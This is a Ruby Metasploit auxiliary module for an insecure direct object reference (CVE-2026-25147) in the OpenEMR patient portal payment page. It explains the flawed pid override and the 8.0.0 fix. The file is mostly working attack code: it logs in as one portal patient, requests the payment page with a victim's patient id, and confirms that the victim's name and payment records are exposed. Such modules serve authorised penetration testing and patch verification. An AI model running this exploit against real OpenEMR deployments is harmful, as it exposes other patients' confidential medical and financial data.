##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR Patient Portal Payment Cross-Patient IDOR prior to 8.0.0',
        'Description' => %q{
          Insecure direct object reference (CWE-639) in the OpenEMR patient portal payment page
          (portal/portal_payment.php) prior to 8.0.0. In a patient-portal session the active
          patient id is pinned to the session ($_SESSION['pid']), but the page then overrides it
          unconditionally from the request:
              $pid = $_REQUEST['pid'] ?? $pid;
              $pid = ($_REQUEST['hidden_patient_code'] ?? null) > 0 ? $_REQUEST['hidden_patient_code'] : $pid;
          A logged-in portal patient can therefore set ?pid=<other patient> and the payment page
          loads that other patient's context (name, invoices/payment records) - a cross-patient
          data exposure by a low-trust portal user. The 8.0.0 fix wraps both assignments in
          `if (!$isPortal) { ... }`, so in a portal session the request override is ignored and
          pid stays the authenticated patient.

          The module authenticates to the portal as an attacker patient, requests the payment page
          with ?pid set to a victim patient, and confirms the page adopted the victim pid
          (hidden_patient_code) - optionally also checking for a victim marker string in the body.
          Read-only: it only issues GETs and does not submit any payment.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25147']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'Attacker portal username', 'amndrA25147']),
        OptString.new('PASSWORD', [true, 'Attacker portal password', '']),
        OptString.new('EMAIL', [true, 'Attacker portal email (portal passaddon)', 'a25147@example.com']),
        OptInt.new('VICTIM_PID', [true, 'Victim patient id to access cross-patient', 900102]),
        OptString.new('VICTIM_MARKER', [false, 'Optional distinctive string in the victim record (e.g. last name)', 'VICTIM25147B']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default'])
      ]
    )
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    res = send_request_cgi('method' => 'GET', 'cookie' => cookie,
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'portal_payment.php'),
                           'vars_get' => { 'site' => datastore['SITE'], 'pid' => datastore['VICTIM_PID'].to_s })
    unless res
      print_error('No response from portal_payment.php')
      return
    end

    body = res.body.to_s
    m = body.match(/hidden_patient_code[^>]*value=['"]?(\d+)/)
    effective_pid = m ? m[1].to_i : nil
    marker = datastore['VICTIM_MARKER'].to_s
    marker_leaked = !marker.empty? && body.include?(marker)

    print_status("GET portal/portal_payment.php?pid=#{datastore['VICTIM_PID']} -> HTTP #{res.code}, len=#{body.length}")
    print_status("page effective pid (hidden_patient_code)=#{effective_pid.inspect}, victim marker leaked=#{marker_leaked}")

    if effective_pid == datastore['VICTIM_PID'] || marker_leaked
      print_good("CVE-2026-25147 confirmed - the portal session was steered to victim patient " \
                 "#{datastore['VICTIM_PID']} via ?pid, exposing that patient's payment context to a " \
                 "different logged-in portal user (cross-patient IDOR). The 8.0.0 fix ignores the " \
                 "request pid override in portal context (if(!isPortal)).")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "portal_payment.php adopted request pid #{datastore['VICTIM_PID']} in a portal session")
    else
      print_error("Not confirmed - page pid stayed #{effective_pid.inspect} (build patched, or victim pid not seeded)")
    end
  end

  def portal_login
    site = datastore['SITE']
    print_status("Authenticating to portal as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => cookie,
      'vars_post' => {
        'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
        'passaddon' => datastore['EMAIL'], 'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from portal login')
      return nil
    end
    loc = res.headers['Location'].to_s
    # OpenEMR portal appends &w (and &c/&p/&u) to the redirect on failure
    if loc.include?('&w')
      print_error('Portal login failed (credentials rejected)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    print_good('Portal authentication successful')
    cookie
  end
end
